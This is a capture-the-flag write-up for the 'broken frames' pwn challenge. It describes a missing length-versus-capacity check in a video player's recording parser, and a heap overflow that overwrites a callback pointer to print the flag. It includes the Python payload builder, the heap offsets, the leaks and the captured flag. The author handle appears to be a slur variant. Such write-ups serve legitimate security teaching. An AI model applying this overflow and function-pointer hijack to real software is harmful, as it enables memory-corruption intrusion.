# broken frames — pwn

Author / Team: niggæ  
Category: pwn  
Difficulty: [not shown]  
Points: 200  

---

## 1. Challenge Overview

broken frames was a pwn challenge from Raijin CTF 2026. the handout, [the archive](a72857998cf56b1413d0381c2f7c4076.zip), unpacked to a single file: [extracted/PictureHouse.bin](extracted/PictureHouse.bin), a stripped ELF64 PIE player.

the challenge text set the scene:

> Our brand-new video player has been acting a little strange lately. Some recordings play beautifully. Others turn the entire screening room into a disaster.
>
> We've left you the player and an empty theater. Bring your own film.
>
> Let's see if you can make the final cut.

the flag format was `RAIJIN{Dynamic-UUID}`, so the goal was simple: make the player read and print its flag file.

## 2. Initial Analysis

`FINAL CUT:` jumped out of the `strings` output. it sat right beside the command menu and the recording tags, which made the flag path look like part of the player itself. one filtered pass confirmed it:

```text
$ strings -a extracted/PictureHouse.bin | grep -oE 'FINAL CUT:|RJFR|RFM1|ARCENECS' | sort -u
ARCENECS
FINAL CUT:
RFM1
RJFR
$ strings -a extracted/PictureHouse.bin | grep -F 'commands:'
commands: OPEN <reel> | SUBMIT | INSPECT | PROCESS | STATUS | CLOSE
```

i also listed the archive to see what came with the player:

```text
$ python3 -c "import zipfile; z=zipfile.ZipFile('a72857998cf56b1413d0381c2f7c4076.zip'); print(z.namelist())"
['PictureHouse.bin']
```

`file` called `PictureHouse.bin` an ELF64 PIE. stripped, yes, but the recording parser was easy to map: every field sits at a fixed offset. the 32-byte header looked like this, little-endian:

```text
0x00  RJFR
0x04  u16 version = 1
0x06  u16 header_len = 0x20
0x08  u16 width
0x0a  u16 height
0x0c  u8  pixel_format = 0
0x0d  u8  frame_count
0x0e  u16 flags = 0
0x10  RFM1
0x14  u32 chunk_len
0x18  u32 reserved = 0
0x1c  u32 ignored
```

the first half of the header is `4 + 2 + 2 + 2 + 2 + 1 + 1 + 2 = 16` bytes. the second half is `RFM1` plus three u32 fields, another 16 bytes, so the declared header length of `0x20` lines up.

validation looked thorough on paper: version, header length, dimensions (1..0x100), pixel format, frame count (1..8), flags, the `RFM1` tag, chunk length (1..0x400), reserved field. then came the check that mattered:

```asm
imul   rax, rdx        ; frame_count * chunk_len
add    rax, 0x20
cmp    rax, 0x4000
jbe    accept
```

after the size check it computed `capacity = width * height` and tucked it at parsed-header offset `0xc`. nowhere did it compare `chunk_len` with `capacity`. set `frame_count = 1` and `chunk_len = 0x400` and the test is `1 * 0x400 + 0x20 = 0x420`, comfortably under `0x4000`. the record sails through even though `width = height = 1` leaves the capacity at one byte.

## 3. Methodology

the mismatch is a heap overflow by construction. on 64-bit glibc, `malloc(1)` rounds up to the 0x20-byte minimum chunk. the user pointer sits 0x10 bytes in, so the next chunk header begins at `frame_user + 0x10`, its size field at `frame_user + 0x18`, and its user pointer at `frame_user + 0x20`. that last address is exactly where the recording struct lands. `PROCESS` allocates the frame first and the 0x48-byte struct right after, with nothing else in between.

i followed `PROCESS` in `objdump -d` and reduced it to pseudocode:

```c
frame = malloc(width * height);   // capacity = 1 byte
rec = malloc(0x48);               // chunk size 0x50
read_exact(0, frame, chunk_len);  // 0x400 bytes
dispatch(rec, frame);             // checks ARCENECS, calls rec->engine
free(rec);
free(frame);
```

the struct gets zeroed, then filled: magic at `+0x00`, zero in the ticket slot at `+0x08`, width at `+0x10`, height at `+0x14`, frame number at `+0x18`, processed flag at `+0x1c`, composer callback at `+0x20`, trailing marker at `+0x28`. since the ticket slot starts at zero, a redirected record needs the leaked ticket there too. `PROCESS` loops `frame_count` times, and with `frame_count = 1` that meant one allocation, one read, one dispatch. the dispatcher at `base + 0x1746` checks the `ARCENECS` magic and nothing else before calling the function pointer at `+0x20`.

the flag routine at `base + 0x1542` was stricter. the first qword has to equal `0x5343454e45435241`, the little-endian bytes `41 52 43 45 4e 45 43 53`, which is just `ARCENECS`. it also wants the global ticket at `0x5018` to be nonzero and `struct+0x08` to match it. get both right and it opens `RJ_FLAG_FILE` (default `/run/raijin/flag`), reads up to 0xff bytes, trims trailing `\n` and `\r`, then prints `FINAL CUT: ` and the buffer.

so the overwrite only needed three values in the right places: the magic, the leaked ticket, and the flag routine address in the callback slot. the rest of the struct did not matter for the flag path.

`INSPECT` handed over both leaks. it prints the callback as `engine` and the ticket as `session ticket`. the callback is set by a RIP-relative `lea` to `0x1504`, which means `engine = PIE base + 0x1504`. from there:

```python
base = engine - 0x1504
target = base + 0x1542
# same thing: target = engine + (0x1542 - 0x1504) = engine + 0x3e
```

one local run leaked engine `0x0000559c8c2b6504`, which put `base` at `0x0000559c8c2b5000` and the target at `0x0000559c8c2b6504 + 0x3e = 0x0000559c8c2b6542`.

before going near the remote, i proved the redirect locally. set `RJ_FLAG_FILE` to a file holding `RAIJIN{local-test-flag-1234}` and pointed the player at it.

## 4. Exploitation / Solution

the 32-byte header was small: `width = height = 1`, one frame, `chunk_len = 0x400`:

```python
import struct

hdr = struct.pack('<4sHHHHBBH', b'RJFR', 1, 0x20, 1, 1, 0, 1, 0)
hdr += b'RFM1' + struct.pack('<II', 0x400, 0) + struct.pack('<I', 0)
assert len(hdr) == 32
```

the client flow was `OPEN test`, `SUBMIT`, the raw 32 bytes, `INSPECT`, `PROCESS`, then the 1024-byte payload. the loop tracks three bits: session open, recording submitted, recording processed. `OPEN` sets the first. `SUBMIT` needs it and sets the second. `PROCESS` wants submitted but not processed. the `SUBMIT` step is not optional, either. without it the command loop reads a line up to 0x80 bytes, stops at a newline or carriage return, and treats the bytes as a command string. `SUBMIT` flips the parser to an exact `read_exact(0, buf, 0x20)`. the accepted recording came back as:

```text
OK recording accepted
recording: 1x1 frames=1 declared=1024 capacity=1 chunk=RFM1
```

`INSPECT` gave back the engine pointer and the session ticket. the struct starts at payload offset `0x20`, so its offsets map straight onto the payload:

```text
struct +0x00  magic      -> payload 0x20
struct +0x08  ticket     -> payload 0x28
struct +0x20  callback   -> payload 0x40
```

the next chunk's size field sits at payload `0x18`. `malloc(0x48)` rounds to a `0x50`-byte chunk, and with the previous-in-use bit set that field becomes `0x51 = 0x50 | 1`. writing `0x51` there kept the adjacent header believable. the diagram makes the layout obvious, one-byte frame buffer first, recording struct right behind it:

![heap layout with a one-byte frame buffer overflowing into the 0x48-byte recording struct](images/heap-overflow.svg)

inside the 1024-byte write, four offsets did the work:

| payload offset | what it overwrote | value |
| --- | --- | --- |
| `0x18` | size field of the adjacent struct chunk | `0x51` |
| `0x20` | struct +0x00, `ARCENECS` magic | `ARCENECS` |
| `0x28` | struct +0x08, session ticket | leaked ticket |
| `0x40` | struct +0x20, engine callback | `base + 0x1542` |

i filled in width, height, frame number, and processed too, so the overwritten record still looked like a record. the payload builder:

```python
payload = bytearray(0x400)
payload[0x18:0x20] = struct.pack('<Q', 0x51)
payload[0x20:0x28] = b'ARCENECS'
payload[0x28:0x30] = struct.pack('<Q', ticket)
payload[0x30:0x34] = struct.pack('<I', 1)  # width
payload[0x34:0x38] = struct.pack('<I', 1)  # height
payload[0x38:0x3c] = struct.pack('<I', 1)  # frame number
payload[0x3c:0x40] = struct.pack('<I', 0)  # processed
payload[0x40:0x48] = struct.pack('<Q', base + 0x1542)
```

the local run printed the fake flag:

```text
FINAL CUT: RAIJIN{local-test-flag-1234}
```

the write starts at the frame user pointer and runs 0x400 bytes. the struct header begins at payload `0x18`, its user area at `0x20`, and the 0x48-byte user area ends at `0x68`. everything past `0x68`, all the way to `0x3ff`, spills into the top chunk. that is why the local process hit `Fatal glibc error: malloc.c:2199 (sysmalloc)` after printing. the callback had already run by then, and the flag was already out.

my first local attempt skipped `SUBMIT` and sent the header straight after `OPEN`. the line reader took the header bytes for a command and answered `ERR unknown command`; the next `INSPECT` got `ERR no recording submitted`. once `SUBMIT` went first and the raw header followed, the overflow reached the callback.

the remote run used the same order. the transcript shows the accepted recording, the inspect leak, `begin playback`, the `FINAL CUT:` line, and finally `OK playback complete`. that recorded service output is what verified the flag.

## 5. Flag

the remote transcript has the service printing the flag right after `begin playback`, and the value matches the `RAIJIN{Dynamic-UUID}` format from the challenge text. i never saw scoreboard acceptance in the captured evidence, and by the time i rechecked, the service was gone. so the verification here is the recorded service output.

```text
RAIJIN{a140bbfe-fffe-4bd0-92f4-44e87e69f26a}
```

## 6. Lessons Learned

the check i would add first is a comparison between the declared length and the derived capacity. the parser tested `frame_count * chunk_len + 0x20 <= 0x4000` and stopped there. it never tested `chunk_len <= width * height`, and one glance at bytes allocated versus bytes read would have shown the mismatch.

command framing is the other habit worth keeping. `SUBMIT` changes the parser from line input to a fixed 32-byte read, so a header sent after `OPEN` is just text. next time i will check whether a command eats a line or a fixed-size blob before writing the client.

last, it pays to test which fields the target actually checks. locally the payload still worked without the extra marker bytes at offset `0x48`; the flag path only needed the magic, ticket, and callback. i did not try other routes, like corrupting the frame fields directly, because the callback overwrite was enough.

## 7. References

- [GNU binutils](https://www.gnu.org/software/binutils/) for `strings` and `objdump`
- [Python 3](https://www.python.org/) for the local test and payload
